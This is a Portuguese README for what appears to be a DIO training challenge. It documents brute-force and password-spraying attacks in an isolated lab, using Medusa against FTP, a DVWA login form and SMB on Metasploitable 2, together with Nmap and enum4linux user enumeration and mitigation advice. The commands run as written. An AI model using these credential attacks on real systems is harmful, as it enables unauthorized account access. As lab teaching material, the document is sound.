# Desafio DIO: Criando um Ataque Brute Force de senhas com Medusa e Kali Linux

## ⚠️ Aviso Legal e Ético
Este repositório e seu conteúdo foram desenvolvidos estritamente para **fins educacionais e de pesquisa em segurança da informação**. Todos os procedimentos descritos devem ser executados **exclusivamente em ambientes de laboratório isolados e controlados** (como máquinas virtuais em rede Host-Only), com autorização explícita dos proprietários dos sistemas. O uso destas ferramentas contra alvos reais sem permissão prévia é ilegal e antiético.

---

## 🎯 Objetivos de Aprendizagem
- Compreender os fundamentos de ataques de força bruta e *password spraying*.
- Utilizar a ferramenta **Medusa** em diferentes protocolos (FTP, HTTP/DVWA, SMB).
- Realizar reconhecimento e enumeração de serviços com **Nmap**.
- Analisar vulnerabilidades comuns de autenticação em aplicações web e serviços de rede.
- Implementar estratégias eficazes de mitigação e defesa contra ataques de força bruta.

---

## 🧪 Arquitetura do Laboratório
O laboratório é configurado em um ambiente virtualizado (ex: Oracle VirtualBox) utilizando uma rede **Host-Only** para garantir total isolamento da rede externa.

- **Atacante:** Kali Linux (IP Exemplo: `192.168.56.101`)
- **Alvo:** Metasploitable 2 / DVWA (IP Exemplo: `192.168.56.102`)
- **Serviços Alvo Principais:**
  - FTP (Porta 21)
  - HTTP / DVWA (Porta 80)
  - SMB / Samba (Porta 445)

### Validação Inicial da Conectividade
```bash
ping -c 4 192.168.56.102
nmap -sV -p 21,80,445 192.168.56.102
```

---

## 📂 Estrutura do Repositório
```text
desafio-dio-medusa-brute-force/
├── README.md
├── wordlists/
│   ├── users.txt
│   └── passwords.txt
├── scripts/
│   └── lab-commands.sh
└── images/
    └── README.md
```

---

## ⚔️ Cenários Práticos de Ataque

### Cenário 1: Força Bruta em FTP
O serviço FTP do Metasploitable 2 (`vsftpd 2.3.4` ou similar) pode ser testado utilizando o módulo `ftp` do Medusa:
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```
*Validação:* Conecte-se via cliente FTP para confirmar o acesso:
```bash
ftp 192.168.56.102
```

### Cenário 2: Automação em Formulário Web - DVWA
Para testar formulários de autenticação web na aplicação vulnerável DVWA (configurada em nível *Low* ou *Medium*):
1. Obtenha o cookie de sessão (`PHPSESSID`) autenticando-se previamente ou capture a requisição.
2. Utilize o Medusa com o módulo HTTP:
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M web-form -m FORM:"dvwa/vulnerabilities/brute/?username=^USER^&password=^PASS^&Login=Login" -m DENY-SIGNAL:"Username and/or password incorrect." -m FORM-METHOD:GET -m COOKIE:"PHPSESSID=<SEU_PHPSESSID>; security=low"
```
*(Nota: Ajustes adicionais nos parâmetros do formulário e cabeçalhos podem ser necessários conforme a versão específica).* 

### Cenário 3: Password Spraying em SMB
O protocolo SMB permite testar múltiplos usuários com um conjunto reduzido de senhas para evitar o bloqueio de contas:
```bash
enum4linux -U 192.168.56.102
nmap -p 445 --script smb-enum-users 192.168.56.102
```
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M smbnt -t 4
```

---

## 🛡️ Recomendações de Mitigação e Prevenção
- **Política de Senhas Fortes:** Exigir senhas complexas, longas e evitar o uso de credenciais padrão/comuns.
- **Autenticação Multifator (MFA):** Implementar MFA em serviços críticos e portais de acesso web/SSH/VPN.
- **Rate Limiting e Lockout de Contas:** Bloquear temporariamente contas ou endereços IP após um número limitado de tentativas consecutivas falhas.
- **Ferramentas de Proteção Ativa:** Utilizar sistemas como **Fail2Ban** para banir automaticamente IPs maliciosos com base em logs de falha de autenticação.
- **Desativação de Serviços Legados:** Desabilitar protocolos inseguros ou desnecessários (como FTP plano e SMBv1).
- **Segmentação de Rede:** Isolar servidores críticos em VLANs restritas com firewalls rigorosos.
- **Monitoramento e SIEM:** Centralizar logs de autenticação e configurar alertas para picos de tentativas de login.

---

## 📚 Referências Oficiais
- [Documentação Oficial do Kali Linux](https://www.kali.org/docs/)
- [Damn Vulnerable Web Application (DVWA)](https://github.com/digininja/DVWA)
- [Repositório e Ferramenta Medusa (JoMo-Kun)](https://github.com/jomo-kun/medusa)
- [Guia Nmap Network Scanning](https://nmap.org/book/man.html)
- [Plataforma DIO (Digital Innovation One)](https://dio.me/)

### Cenário 3: Password Spraying em SMB
Antes de executar o Medusa, execute os seguintes comandos para enumeração de usuários:
```bash
enum4linux -U 192.168.56.102
nmap -p 445 --script smb-enum-users 192.168.56.102
```
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M smbnt -t 4
```